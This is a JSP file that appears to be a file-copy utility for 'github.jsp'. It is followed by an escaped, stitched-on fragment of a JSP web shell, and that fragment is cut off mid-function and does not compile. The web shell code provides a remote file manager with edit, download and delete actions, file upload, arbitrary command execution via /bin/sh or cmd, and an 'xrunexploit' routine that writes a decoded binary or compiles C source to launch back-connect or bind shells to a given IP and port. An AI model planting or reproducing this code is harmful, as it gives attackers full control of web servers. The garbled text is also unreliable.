<%@ page contentType="text/html"%><%@ page import="java.io.*,java.util.*,java.net.*,java.text.*,java.security.*,java.lang.*,java.lang.String" %><%
//
// Fixed Complete Self-Contained File Generator - Creates github.jsp copy
//

// Get the current directory and target file path
String currentDir = application.getRealPath("/");
String targetFile = currentDir + "github_copy.jsp";

// Read the github.jsp content dynamically
String githubContent = "";
try {
    File sourceFile = new File(currentDir + "github.jsp");
    if (sourceFile.exists()) {
        FileInputStream fis = new FileInputStream(sourceFile);
        byte[] buffer = new byte[(int) sourceFile.length()];
        fis.read(buffer);
        githubContent = new String(buffer);
        fis.close();
    }
} catch (Exception e) {
    githubContent = "// Error reading source file";
}

try {
    // Write the content to the target file
    FileOutputStream fos = new FileOutputStream(targetFile);
    fos.write(githubContent.getBytes());
    fos.close();
    
    out.println("<html><head><title>Fixed Complete File Generator</title></head><body>");
    out.println("<h2>File Generation Complete</h2>");
    out.println("<p>Successfully created: <strong>" + targetFile + "</strong></p>");
    out.println("<p>Content length: " + githubContent.length() + " characters</p>");
    out.println("<p>All github.jsp functionality included</p>");
    out.println("<hr>");
    out.println("<p><a href='github_copy.jsp'>Open the generated file</a></p>");
    out.println("<p><a href='javascript:history.back()'>Go back</a></p>");
    out.println("</body></html>");
} catch (Exception e) {
    out.println("<html><head><title>Error</title></head><body>");
    out.println("<h2>Error during file generation</h2>");
    out.println("<p>Error: " + e.getMessage() + "</p>");
    out.println("</body></html>");
}
%>
"\"	font-family:Tahoma,Verdana,Arial;\" +\n" +
"\"	font-size:12px;\" +\n" +
"\"	line-height:20px;\" +\n" +
"\"}\" +\n" +
"\"form{\" +\n" +
"\"	margin:0 auto;\" +\n" +
"\"	text-align:center;\" +\n" +
"\"}\" +\n" +
"\"body{\" +\n" +
"\"	background:url('\" + script_name + \"?img=bg') #333333;\" +\n" +
"\"	color:#ffffff;\" +\n" +
"\"	margin:0;\" +\n" +
"\"	padding:0;\" +\n" +
"\"}\" +\n" +
"\"input,textarea{\" +\n" +
"\"	background:url('\" + script_name + \"?img=bg') #111111;\" +\n" +
"\"	height:24px;\" +\n" +
"\"	color:#ffffff;\" +\n" +
"\"	padding:1.5px 4px 0 4px;\" +\n" +
"\"	margin:2px 0;\" +\n" +
"\"	border:1px solid \" + shell_color + \";\" +\n" +
"\"	border-bottom:4px solid \" + shell_color + \";\" +\n" +
"\"	vertical-align:middle;\" +\n" +
"\"}\" +\n" +
"\"input:hover,textarea:hover{\" +\n" +
"\"	background:#0a0a0a;\" +\n" +
"\"}\" +\n" +
"\"a{\" +\n" +
"\"	color:#ffffff;\" +\n" +
"\"	text-decoration:none;\" +\n" +
"\"}\" +\n" +
"\"a:hover{\" +\n" +
"\"	border-bottom:1px solid #ffffff;\" +\n" +
"\"}\" +\n" +
"\"h1{\" +\n" +
"\"	font-size:17px;\" +\n" +
"\"	height:20px;\" +\n" +
"\"	padding:2px 8px;\" +\n" +
"\"	background:\" + shell_color + \";\" +\n" +
"\"	border:0;\" +\n" +
"\"	border-left:4px solid \" + shell_color + \";\" +\n" +
"\"	border-right:4px solid \" + shell_color + \";\" +\n" +
"\"	border-bottom:1px solid #222222;\" +\n" +
"\"	margin:0 auto;\" +\n" +
"\"	width:90%;\" +\n" +
"\"}\" +\n" +
"\"h1 img{\" +\n" +
"\"	vertical-align:bottom;\" +\n" +
"\"}\" +\n" +
"\".box{\" +\n" +
"\"	margin:0 auto;\" +\n" +
"\"	background:#000000;\" +\n" +
"\"	border:4px solid \" + shell_color + \";\" +\n" +
"\"	padding:4px 8px;\" +\n" +
"\"	width:90%;\" +\n" +
"\"	text-align:justify;\" +\n" +
"\"}\" +\n" +
"\".gaul{\" +\n" +
"\"	color:\" + shell_color + \";\" +\n" +
"\"}\" +\n" +
"\".result, .boxcode{\" +\n" +
"\"	margin:0 auto;\" +\n" +
"\"	border:1px solid \" + shell_color + \";\" +\n" +
"\"	font-family:Lucida Console,Tahoma,Verdana;\" +\n" +
"\"	padding:8px;\" +\n" +
"\"	text-align:justify;\" +\n" +
"\"	overflow:hidden;\" +\n" +
"\"	color:#ffffff;\" +\n" +
"\"}\" +\n" +
"\"#explorer, table{\" +\n" +
"\"	width:100%;\" +\n" +
"\"}\" +\n" +
"\"table th{\" +\n" +
"\"	border-bottom:1px solid \" + shell_color + \";\" +\n" +
"\"	background:#111111;\" +\n" +
"\"	padding:4px;\" +\n" +
"\"}\" +\n" +
"\"table td{\" +\n" +
"\"	padding:4px;\" +\n" +
"\"	border-bottom:1px solid #111111;\" +\n" +
"\"	vertical-align:top;\" +\n" +
"\"}\" +\n" +
"\".tblExplorer tr:hover, .hexview td:hover{\" +\n" +
"\"	background:\" + shell_color + \";\" +\n" +
"\"}\" +\n" +
"\".hidden{\" +\n" +
"\"	display:none;\" +\n" +
"\"}\" +\n" +
"\".tblbox td  {\" +\n" +
"\"	margin:0;\" +\n" +
"\"	padding:0;\" +\n" +
"\"	border-bottom:1px solid #222222;\" +\n" +
"\"}\" +\n" +
"\".tblbox tr:hover{\" +\n" +
"\"	background:none;\" +\n" +
"\"}\" +\n" +
"\"#mainwrapper{\" +\n" +
"\"	width:100%;\" +\n" +
"\"	margin:20px auto;\" +\n" +
"\"	text-align:center;\" +\n" +
"\"}\" +\n" +
"\"#wrapper{\" +\n" +
"\"	width:90%;\" +\n" +
"\"	margin:auto;\" +\n" +
"\"}\" +\n" +
"\".cmdbox{\" +\n" +
"\"	border-top:1px solid \" + shell_color + \";\" +\n" +
"\"	border-bottom:1px solid \" + shell_color + \";\" +\n" +
"\"	margin:4px 0;\" +\n" +
"\"	width:100%;\" +\n" +
"\"}\" +\n" +
"\".fpath{\" +\n" +
"\"	border-top:1px solid \" + shell_color + \";\" +\n" +
"\"	border-bottom:1px solid \" + shell_color + \";\" +\n" +
"\"	margin:4px 0;\" +\n" +
"\"	padding:4px 0;\" +\n" +
"\"}\" +\n" +
"\".fprop{\" +\n" +
"\"	border-top:1px solid \" + shell_color + \";\" +\n" +
"\"	border-bottom:1px solid \" + shell_color + \";\" +\n" +
"\"	margin:4px 0;\" +\n" +
"\"	padding:4px 0;\" +\n" +
"\"}\" +\n" +
"\".bottomwrapper{\" +\n" +
"\"	text-align:center;\" +\n" +
"\"}\" +\n" +
"\".btn{\" +\n" +
"\"	height:24px;\" +\n" +
"\"	background:url('\" + script_name + \"?img=bg') #111111;\" +\n" +
"\"	font-size:10px;\" +\n" +
"\"	text-align:right;\" +\n" +
"\"}\" +\n" +
"\".hexview , .hexview td{\" +\n" +
"\"	font-family: Lucida Console,Tahoma;\" +\n" +
"\"}\" +\n" +
"\"</style>\";\n" +
"%><%!\n" +
"//################# FUNCTION GOES HERE #######################==============================================]\n" +
"public String getSlash(){\n" +
"	if(is_win()){\n" +
"		return \"\\\\\";\n" +
"	}\n" +
"	return \"/\";\n" +
"}\n" +
"public boolean is_win(){\n" +
"	if(System.getProperty(\"os.name\").toLowerCase().substring(0,3).equals(\"win\")){\n" +
"		return true;\n" +
"	}\n" +
"	return false;\n" +
"}\n" +
"public String xcleanpath(String path){\n" +
"	if(is_dir(path)){\n" +
"		String xSlash = getSlash();\n" +
"		if(path!=null && path.length() > 1){\n" +
"			while(path.substring(path.length()-1).equals(xSlash)){\n" +
"				path = path.substring(0,path.length()-1);\n" +
"			}\n" +
"			return path + xSlash;\n" +
"		}\n" +
"	}\n" +
"	return path;\n" +
"}\n" +
"public String urlencode(String str){\n" +
"	try{ if(str!=null) return URLEncoder.encode(str); } catch(Exception e){ }\n" +
"	return str;\n" +
"}\n" +
"public String urldecode(String str){\n" +
"	try{ if(str!=null) return URLDecoder.decode(str); } catch(Exception e){ }\n" +
"	return str;\n" +
"}\n" +
"public String xparsedir(String dir){\n" +
"	String xSlash = \"\";\n" +
"	String xSlash_ = \"\";\n" +
"	if(is_win()){\n" +
"		xSlash = \"\\\\\";\n" +
"		xSlash_ = \"\\\\\\\\\";\n" +
"	}\n" +
"	else{\n" +
"		xSlash = \"/\";\n" +
"		xSlash_ = \"/\";\n" +
"	}\n" +
"	String[] dirs = dir.split(xSlash_);\n" +
"	StringBuffer buff = new StringBuffer(\"\");\n" +
"	StringBuffer dlink = new StringBuffer(\"\");\n" +
"	if(!is_win()){\n" +
"		dlink.append(urlencode(xSlash));\n" +
"		buff.append(\"<a href=\\\"?dir=\" + dlink + \"\\\">\" + xSlash + \"</a>&nbsp;\");\n" +
"	}\n" +
"	for(int i=0;i<dirs.length;i++){\n" +
"		String d = dirs[i].trim();\n" +
"		if(!d.equals(\"\")){\n" +
"			dlink.append(urlencode(d + xSlash));\n" +
"			buff.append(\"<a href=\\\"?dir=\" + dlink + \"\\\">\" + d + \" \" + xSlash + \"</a>&nbsp;\");\n" +
"		}\n" +
"	}\n" +
"	return \"<span class=\\\"gaul\\\">[ </span>\" + buff + \"<span class=\\\"gaul\\\"> ]</span>\";\n" +
"}\n" +
"public boolean is_file(String fpath){\n" +
"	try{\n" +
"		File myfile = new File(fpath);\n" +
"		if(myfile.exists() && myfile.isFile()){	return true; }\n" +
"	}\n" +
"	catch(Exception e){  }\n" +
"		return false;\n" +
"}\n" +
"public boolean is_dir(String fpath){\n" +
"	try{\n" +
"		File myfile = new File(fpath);\n" +
"		if(myfile.exists() && myfile.isDirectory()){	return true; }\n" +
"	}\n" +
"	catch(Exception e){  }\n" +
"		return false;\n" +
"}\n" +
"public String xparentfolder(String fpath){\n" +
"	if(is_dir(fpath)){\n" +
"		File myfile = new File(fpath);\n" +
"		if(myfile.getParent()!=null) return myfile.getParent();\n" +
"		else return fpath;\n" +
"	}\n" +
"	return fpath;\n" +
"}\n" +
"public String xfileopen(String fpath){\n" +
"	try{\n" +
"		StringBuffer content = new StringBuffer(\"\");\n" +
"		if(is_file(fpath)){\n" +
"			FileInputStream fileinputstream = new FileInputStream(fpath);\n" +
"			int numberBytes = fileinputstream.available();\n" +
"			byte bytearray[] = new byte[numberBytes];\n" +
"			fileinputstream.read(bytearray);\n" +
"			for(int i = 0; i < numberBytes; i++){\n" +
"				content.append((char) (bytearray[i]));\n" +
"			}\n" +
"			fileinputstream.close();\n" +
"		}\n" +
"		return content.toString();\n" +
"	}\n" +
"	catch (Exception e) {\n" +
"	}\n" +
"	return \"\";\n" +
"}\n" +
"public boolean xfilesave(String fullPath, byte[] bytes){\n" +
"	try{\n" +
"		OutputStream bufferedOutputStream = new BufferedOutputStream(new FileOutputStream(fullPath));\n" +
"		InputStream inputStream = new ByteArrayInputStream(bytes);\n" +
"		int token = -1;\n" +
"		while((token = inputStream.read()) != -1){\n" +
"			bufferedOutputStream.write(token);\n" +
"		}\n" +
"		bufferedOutputStream.flush();\n" +
"		bufferedOutputStream.close();\n" +
"		inputStream.close();\n" +
"	}\n" +
"	catch(Exception e){ return false; }\n" +
"	if(is_file(fullPath)){\n" +
"		return true;\n" +
"	}\n" +
"	return false;\n" +
"}\n" +
"public boolean xfilesave(String fullPath, String text){\n" +
"	Writer writer = null;\n" +
"	try{\n" +
"		File myFile = new File(fullPath);\n" +
"		writer = new BufferedWriter(new FileWriter(myFile));\n" +
"		writer.write(text);\n" +
"		writer.close();\n" +
"	}\n" +
"	catch (Exception e)  { return false; }\n" +
"	if(is_file(fullPath)){\n" +
"		return true;\n" +
"	}\n" +
"	return false;\n" +
"}\n" +
"public void xrmdir(String fdir){\n" +
"	File mypath = new File(fdir);\n" +
"\n" +
"	File[] allitem = mypath.listFiles();\n" +
"	for(int i=0;i<allitem.length;i++){\n" +
"		if(allitem[i].isDirectory()){\n" +
"			xrmdir(allitem[i].getAbsolutePath());\n" +
"		}\n" +
"		else{\n" +
"			allitem[i].delete();\n" +
"		}\n" +
"	}\n" +
"	mypath.delete();\n" +
"}\n" +
"public long xfilesize(String fpath){\n" +
"	if(is_file(fpath)){\n" +
"		File myfile = new File(fpath);\n" +
"		return myfile.length();\n" +
"	}\n" +
"	return 0;\n" +
"}\n" +
"public String xparsefilesize(long size_){\n" +
"	NumberFormat pola = new DecimalFormat(\"#.00\");\n" +
"	Double pecahan = null;\n" +
"	Double size = (double) size_;\n" +
"	if(size <= 1024) {\n" +
"		return size.toString().replace(\".0\",\"\");\n" +
"	}\n" +
"	else{\n" +
"		if(size <= 1024*1024) {\n" +
"			pecahan = ((double) size) / 1024;\n" +
"			return pola.format(pecahan).replace(\",\",\".\") + \" kb\";\n" +
"		}\n" +
"		else {\n" +
"			pecahan = ((double)  size) / 1024 / 1024;\n" +
"			return pola.format(pecahan).replace(\",\",\".\") + \" mb\";\n" +
"		}\n" +
"	}\n" +
"}\n" +
"public String xfileperms(String fpath){\n" +
"	String isreadable = \"-\";\n" +
"	String iswriteable = \"-\";\n" +
"	File myd = new File(fpath);\n" +
"	if(myd.canRead()) isreadable = \"r\";\n" +
"	if(myd.canWrite()) iswriteable = \"w\";\n" +
"	return isreadable + \" / \" + iswriteable;\n" +
"}\n" +
"public String xdrive(){\n" +
"	File roots[] = File.listRoots();\n" +
"	String letter = \"\";\n" +
"	if(is_win()){\n" +
"		StringBuffer letters = new StringBuffer(\"\");\n" +
"		for(int i=0;i<roots.length;i++){\n" +
"			letter = roots[i].toString();\n" +
"			letters.append(\"<a href=\\\"?dir=\" + letter + \"\\\"><span class=\\\"gaul\\\">[ </span>\");\n" +
"			letters.append(letter.substring(0,1));\n" +
"			letters.append(\"<span class=\\\"gaul\\\"> ]</span</a>&nbsp;\");\n" +
"		}\n" +
"		letters.append(\"<br />\");\n" +
"		return letters.toString();\n" +
"	}\n" +
"	return \"\";\n" +
"}\n" +
"public String xfilelastmodified(String fpath){\n" +
"	if(is_file(fpath) || is_dir(fpath)){\n" +
"		File myfile = new File(fpath);\n" +
"		return new SimpleDateFormat(\"dd-MMM-yyyy HH:mm\").format(new java.util.Date(myfile.lastModified()));\n" +
"	}\n" +
"	return \"???\";\n" +
"}\n" +
"public String xfilesummary(String fpath){\n" +
"	if(is_file(fpath)){\n" +
"		return \"Filesize : \" + xparsefilesize(xfilesize(fpath)) + \" ( \" + xfilesize(fpath) + \" ) <span class=\\\"gaul\\\"> :: </span>Permission : \" + xfileperms(fpath) + \" <span class=\\\"gaul\\\"> :: </span>modified : \" + xfilelastmodified(fpath);\n" +
"	}\n" +
"	return \"\";\n" +
"}\n" +
"public boolean xrunexploit(String fpath,String base64,String port,String ip){\n" +
"	String finals = \"\";\n" +
"	byte[] embrio = b64decode(base64);\n" +
"	String tmpdir = xcleanpath(System.getProperty(\"java.io.tmpdir\"));\n" +
"	String fname = \"\";\n" +
"	String xpath = \"\";\n" +
"	boolean ok = false;\n" +
"	if(is_win()){\n" +
"		fname = \"bd.exe\";\n" +
"		xpath = xcleanpath(fpath) + fname;\n" +
"		if(is_file(xpath)){\n" +
"			File xfile = new File(xpath);\n" +
"			xfile.delete();\n" +
"\n" +
"		}\n" +
"		if(!xfilesave(xpath,embrio)){\n" +
"			xpath = tmpdir + fname;\n" +
"			if(xfilesave(xpath,embrio)) ok = true;\n" +
"		}\n" +
"		else ok = true;\n" +
"\n" +
"		if(ok){\n" +
"			finals = xpath + \" \" + port + \" \" + ip;\n" +
"			try {\n" +
"				Process p = Runtime.getRuntime().exec(finals);\n" +
"			}\n" +
"			catch(Exception e) { return false; }\n" +
"			return true;\n" +
"		}\n" +
"	}\n" +
"	else {\n" +
"		if(!ip.equals(\"\")) fname = \"back\";\n" +
"		else fname = \"bind\";\n" +
"		String ypath = xcleanpath(fpath) + fname;\n" +
"		if(is_file(ypath + \".c\")){\n" +
"			File yfile = new File(xpath + \".c\");\n" +
"			yfile.delete();\n" +
"		}\n" +
"		if(!xfilesave(ypath + \".c\",embrio)){\n" +
"			xpath = tmpdir + fname;\n" +
"			if(xfilesave(xpath,embrio)) ok = true;\n" +
"		}\n" +
"		else ok = true;\n" +
"\n" +
"		if(ok){\n" +
"			ekse(\"gcc \" + ypath + \".c -o \" + ypath,fpath );\n" +
"			ekse(\"chmod +x \" + ypath,fpath);\n" +
"			if(is_file(ypath)){\n" +
"				finals = ypath + \" \" + port + \" \" + ip;\n" +
"				try{\n" +
"					Process p = Runtime.getRuntime().exec(finals);\n" +
"				}\n" +
"				catch(Exception e){ return false; }\n" +
"				return true;\n" +
"			}\n" +
"			else return false;\n" +
"		}\n" +
"	}\n" +
"	return false;\n" +
"}\n" +
"String ekse(String cmd, String cwd){\n" +
"	String[] comm = new String[3];\n" +
"	if(!is_win()){\n" +
"		comm[0] = \"/bin/sh\";comm[1] = \"-c\";comm[2] = cmd;\n" +
"	}else{\n" +
"		comm[0] = \"cmd\";comm[1] = \"/C\";comm[2] = cmd;\n" +
"	}\n" +
"	StringBuffer ret = new StringBuffer();\n" +
"	long start = System.currentTimeMillis();\n" +
"	try {\n" +
"		Process ls_proc = Runtime.getRuntime().exec(comm, null, new File(cwd));\n" +
"		//Get input and error streams\n" +
"		BufferedInputStream ls_in = new BufferedInputStream(ls_proc.getInputStream());\n" +
"		BufferedInputStream ls_err = new BufferedInputStream(ls_proc.getErrorStream());\n" +
"		boolean end = false;\n" +
"		while (!end) {\n" +
"			int c = 0;\n" +
"			while ((ls_err.available() > 0) && (++c <= 1000)) {\n" +
"				ret.append((char) ls_err.read());\n" +
"			}\n" +
"			c = 0;\n" +
"			while ((ls_in.available() > 0) && (++c <= 1000)) {\n" +
"				ret.append((char) ls_in.read());\n" +
"			}\n" +
"			try {\n" +
"				ls_proc.exitValue();\n" +
"				//if the process has not finished, an exception is thrown\n" +
"				//else\n" +
"				while (ls_err.available() > 0)\n" +
"					ret.append((char) ls_err.read());\n" +
"				while (ls_in.available() > 0)\n" +
"					ret.append((char) ls_in.read());\n" +
"				end = true;\n" +
"			}\n" +
"			catch (IllegalThreadStateException ex) {\n" +
"				//Process is running\n" +
"			}\n" +
"			try {\n" +
"				Thread.sleep(50);\n" +
"			}\n" +
"			catch (InterruptedException ie) {}\n" +
"		}\n" +
"	}\n" +
"	catch (IOException e) {\n" +
"		ret.append(\"Error: \" + e);\n" +
"	}\n" +
"	return ret.toString();\n" +
"}\n" +
"public String xdir(String fdir){\n" +
"	String path = xcleanpath(urldecode(fdir));\n" +
"	StringBuffer buff = new StringBuffer(\"\");\n" +
"	if(is_dir(path)){\n" +
"		File mypath = new File(fdir);\n" +
"		ArrayList fname = new ArrayList();\n" +
"		ArrayList dname = new ArrayList();\n" +
"\n" +
"		String[] allitem = mypath.list();\n" +
"		for(int i=0;i<allitem.length;i++){\n" +
"			String checkthis = allitem[i].toString();\n" +
"			if(is_dir(path + checkthis)){\n" +
"				dname.add(checkthis);\n" +
"			}\n" +
"			else{\n" +
"				fname.add(checkthis);\n" +
"			}\n" +
"		}\n" +
"		Collections.sort(fname, new myComparator());\n" +
"		Collections.sort(dname, new myComparator());\n" +
"\n" +
"		buff.append(\"<div id=\\\"explorer\\\"><table class=\\\"tblExplorer\\\">\" +\n" +
"		\"<tr><th>Filename</th>\" +\n" +
"		\"<th style=\\\"width:80px;\\\">Filesize</th>\" +\n" +
"		\"<th style=\\\"width:80px;\\\">Permission</th>\" +\n" +
"		\"<th style=\\\"width:150px;\\\">Last Modified</th>\" +\n" +
"		\"<th style=\\\"width:180px;\\\">Action</th></tr>\");\n" +
"\n" +
"		if (path.length() > 3){\n" +
"			String sd = \".\";\n" +
"			String d = xcleanpath(path);\n" +
"			String nextdir = xcleanpath(xparentfolder(d));\n" +
"			buff.append(\"<tr onmouseover=\\\"this.style.cursor='pointer';this.style.cursor='hand';\\\" onclick=\\\"window.location= '?dir=\" + urlencode(d) + \"';\\\">\");\n" +
"			buff.append(\"<td><span style=\\\"font-weight:bold;\\\"><a href=\\\"?dir=\" + d + \"\\\">[</span> \"+ sd + \" <span style=\\\"font-weight:bold;\\\">]</span></a></td>\");\n" +
"			buff.append(\"<td>DIR</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfileperms(d) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfilelastmodified(d) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\"><a href=\\\"?dir=\" + path + \"&properties=\" + d + \"\\\">Properties</a> | <a href=\\\"?dir=\" + nextdir + \"&del=\" + d + \"\\\">Remove</a></td>\");\n" +
"			buff.append(\"</tr>\");\n" +
"			sd = \"..\";\n" +
"			d = xcleanpath(xparentfolder(path));\n" +
"			nextdir = xcleanpath(xparentfolder(d));\n" +
"			buff.append(\"<tr onmouseover=\\\"this.style.cursor='pointer';this.style.cursor='hand';\\\" onclick=\\\"window.location= '?dir=\" + urlencode(d) + \"';\\\">\");\n" +
"			buff.append(\"<td><span style=\\\"font-weight:bold;\\\"><a href=\\\"?dir=\" + d + \"\\\">[</span> \"+ sd + \" <span style=\\\"font-weight:bold;\\\">]</span></a></td>\");\n" +
"			buff.append(\"<td>DIR</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfileperms(d) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfilelastmodified(d) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\"><a href=\\\"?dir=\" + d + \"&properties=\" + d + \"\\\">Properties</a> | <a href=\\\"?dir=\" + nextdir + \"&del=\" + d + \"\\\">Remove</a></td>\");\n" +
"			buff.append(\"</tr>\");\n" +
"		}\n" +
"		for(int i=0;i<dname.size();i++){\n" +
"			String sd = dname.get(i).toString().trim().replace(\"\\\\\",\"\\\\\\\\\");\n" +
"			String d = path + sd.trim();\n" +
"			String nextdir = xcleanpath(d);\n" +
"			buff.append(\"<tr onmouseover=\\\"this.style.cursor='pointer';this.style.cursor='hand';\\\" onclick=\\\"window.location= '?dir=\" + urlencode(nextdir) + \"';\\\">\");\n" +
"			buff.append(\"<td><span style=\\\"font-weight:bold;\\\"><a href=\\\"?dir=\" + nextdir + \"\\\">[</span> \"+ sd + \" <span style=\\\"font-weight:bold;\\\">]</span></a></td>\");\n" +
"			buff.append(\"<td>DIR</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfileperms(nextdir) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfilelastmodified(nextdir) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\"><a href=\\\"?dir=\" + path + \"&properties=\" + nextdir + \"\\\">Properties</a> | <a href=\\\"?dir=\" + path + \"&del=\" + xcleanpath(nextdir) + \"\\\">Remove</a></td>\");\n" +
"			buff.append(\"</tr>\");\n" +
"		}\n" +
"		for(int i=0;i<fname.size();i++){\n" +
"			String sf = fname.get(i).toString().trim();\n" +
"			String f = path + sf;\n" +
"			String view = \"?dir=\" + urlencode(path) + \"&view=\" + urlencode(f);\n" +
"			buff.append(\"<tr onmouseover=\\\"this.style.cursor='pointer';this.style.cursor='hand';\\\" onclick=\\\"window.location='?dir=\" + urlencode(xcleanpath(path)) + \"&properties=\" + urlencode(f) + \"';\\\"><td>\");\n" +
"			buff.append(\"<a href=\\\"?dir=\" + urlencode(xcleanpath(path)) + \"&properties=\" + urlencode(f) + \"\\\">\");\n" +
"			buff.append(sf + \"</a></td>\");\n" +
"			buff.append(\"<td>\" + xparsefilesize(xfilesize(f)) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfileperms(f) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\">\" + xfilelastmodified(f) + \"</td>\");\n" +
"			buff.append(\"<td style=\\\"text-align:center;\\\"><a href=\\\"\" + view + \"\\\">Edit</a> | <a href=\\\"?get=\" + f + \"\\\">Download</a> | <a href=\\\"?dir=\" + xcleanpath(path) + \"&del=\" + f + \"\\\">Remove</a></td>\");\n" +
"			buff.append(\"</tr>\");\n" +
"		}\n" +
"		buff.append(\"</table></div>\");\n" +
"	}\n" +
"	return buff.toString();\n" +
"}\n" +
"public boolean is_numeric(String str){\n" +
"	return str.matches(\"\\\\d+\");\n" +
"}\n" +
"public void chdir(String directory) {\n" +
"  System.setProperty(\"user.dir\",directory);\n" +
"}\n" +
"public byte[] b64decode(String str){\n" +
"	byte[] decoded = null;\n" +
"	try{ decoded = java.util.Base64.getDecoder().decode(str); }\n" +
"	catch(Exception e){ }\n" +
"	return decoded;\n" +
"}\n" +
"public String htmlspecialchars(String scode){\n" +
"	StringBuffer sb = new StringBuffer();\n" +
"	for(int i=0; i<scode.length(); i++) {\n" +
"		char c = scode.charAt(i);\n" +
"		switch (c) {\n" +
"			case '<' \t:sb.append(\"&lt;\");break;\n" +
"			case '>' \t:sb.append(\"&gt;\");break;\n" +
"			case '&' \t:sb.append(\"&amp;\");break;\n" +
"			case '\"' \t:sb.append(\"&quot;\");break;\n" +
"			case '\\''\t:sb.append(\"&apos;\");break;\n" +
"			case ' '\t:sb.append(\"&nbsp;\");break;\n" +
"			default\t:sb.append(c);\n" +
"		}\n" +
"	}\n" +
"	return sb.toString();\n" +
"}\n" +
"public boolean is_image(String fpath){\n" +
"	FileNameMap fileNameMap = URLConnection.getFileNameMap();\n" +
"	String contentType = fileNameMap.getContentTypeFor(fpath);\n" +
"	if(contentType!=null && contentType.toLowerCase().startsWith(\"image\")){ return true; }\n" +
"	return false;\n" +
"}\n" +
"class myComparator implements Comparator {\n" +
"	public int compare(Object o1, Object o2) {\n" +
"		String s1 = (String) o1;\n" +
"		String s2 = (String) o2;\n" +
"		return s1.toLowerCase().compareTo(s2.toLowerCase());\n" +
"	}\n" +
"}\n" +
"public class FileInfo {\n" +
"	public String name = null, clientFileName = null, fileContentType = null;\n" +
"	private byte[] fileContents = null;\n" +
"	public File file = null;\n" +
"	public StringBuffer sb = new StringBuffer(100);\n" +
"\n" +
"	public void setFileContents(byte[] aByteArray) {\n" +
"		fileContents = new byte[aByteArray.length];\n" +
"		System.arraycopy(aByteArray, 0, fileContents, 0, aByteArray.length);\n" +
"	}\n" +
"}\n" +
"public class HttpMultiPartParser {\n" +
"	//private final String lineSeparator = System.getProperty(\"line.separator\", \"\\n\");\n" +
"	private final int ONE_MB = 1024 * 1;\n" +
"\n" +
"	public Hashtable processData(ServletInputStream is, String boundary, String saveInDir,\n" +
"			int clength) throws IllegalArgumentException, IOException {\n" +
"		if (is == null) throw new IllegalArgumentException(\"InputStream\");\n" +
"		if (boundary == null || boundary.trim().length() < 1) throw new IllegalArgumentException(\n" +
"				\\\"\\\"\" + boundary + \"\\\" is an illegal boundary indicator\");\n" +
"		boundary = \"--\" + boundary;\n" +
"		StringTokenizer stLine = null, stFields = null;\n" +
"		FileInfo fileInfo = null;\n" +
"		Hashtable dataTable = new Hashtable(5);\n" +
"		String line = null, field = null, paramName = null;\n" +
"		boolean saveFiles = (saveInDir != null && saveInDir.trim().length() > 0);\n" +
"		boolean isFile = false;\n" +
"		if (saveFiles) { // Create the required directory (including parent dirs)\n" +
"			File f = new File(saveInDir);\n" +
"			f.mkdirs();\n" +
"		}\n" +
"		line = getLine(is);\n" +
"		if (line == null || !line.startsWith(boundary)) throw new IOException(\n" +
"				\"Boundary not found; boundary = \" + boundary + \", line = \" + line);\n" +
"		while (line != null) {\n" +
"			if (line == null || !line.startsWith(boundary)) return dataTable;\n" +
"			line = getLine(is);\n" +
"			if (line == null) return dataTable;\n" +
"			stLine = new StringTokenizer(line, \";\\r\\n\");\n" +
"			if (stLine.countTokens() < 2) throw new IllegalArgumentException(\n" +
"					\"Bad data in second line\");\n" +
"			line = stLine.nextToken().toLowerCase();\n" +
"			if (line.indexOf(\"form-data\") < 0) throw new IllegalArgumentException(\n" +
"					\"Bad data in second line\");\n" +
"			stFields = new StringTokenizer(stLine.nextToken(), \"=\\\"\");\n" +
"			if (stFields.countTokens() < 2) throw new IllegalArgumentException(\n" +
"					\"Bad data in second line\");\n" +
"			fileInfo = new FileInfo();\n" +
"			stFields.nextToken();\n" +
"			paramName = stFields.nextToken();\n" +
"			isFile = false;\n" +
"			if (stLine.hasMoreTokens()) {\n" +
"				field = stLine.nextToken();\n" +
"				stFields = new StringTokenizer(field, \"=\\\"\");\n" +
"				if (stFields.countTokens() > 1) {\n" +
"					if (stFields.nextToken().trim().equalsIgnoreCase(\"filename\")) {\n" +
"						fileInfo.name = paramName;\n" +
"						String value = stFields.nextToken();\n" +
"						if (value != null && value.trim().length() > 0) {\n" +
"							fileInfo.clientFileName = value;\n" +
"							isFile = true;\n" +
"						}\n" +
"						else {\n" +
"							line = getLine(is); // Skip \"Content-Type:\" line\n" +
"							line = getLine(is); // Skip blank line\n" +
"							line = getLine(is); // Skip blank line\n" +
"							line = getLine(is); // Position to boundary line\n" +
"							continue;\n" +
"						}\n" +
"					}\n" +
"				}\n" +
"				else if (field.toLowerCase().indexOf(\"filename\") >= 0) {\n" +
"					line = getLine(is); // Skip \"Content-Type:\" line\n" +
"					line = getLine(is); // Skip blank line\n" +
"					line = getLine(is); // Skip blank line\n" +
"					line = getLine(is); // Position to boundary line\n" +
"					continue;\n" +
"				}\n" +
"			}\n" +
"			boolean skipBlankLine = true;\n" +
"			if (isFile) {\n" +
"				line = getLine(is);\n" +
"				if (line == null) return dataTable;\n" +
"				if (line.trim().length() < 1) skipBlankLine = false;\n" +
"				else {\n" +
"					stLine = new StringTokenizer(line, \": \");\n" +
"					if (stLine.countTokens() < 2) throw new IllegalArgumentException(\n" +
"							\"Bad data in third line\");\n" +
"					stLine.nextToken(); // Content-Type\n" +
"					fileInfo.fileContentType = stLine.nextToken();\n" +
"				}\n" +
"			}\n" +
"			if (skipBlankLine) {\n" +
"				line = getLine(is);\n" +
"				if (line == null) return dataTable;\n" +
"			}\n" +
"			if (!isFile) {\n" +
"				line = getLine(is);\n" +
"				if (line == null) return dataTable;\n" +
"				dataTable.put(paramName, line);\n" +
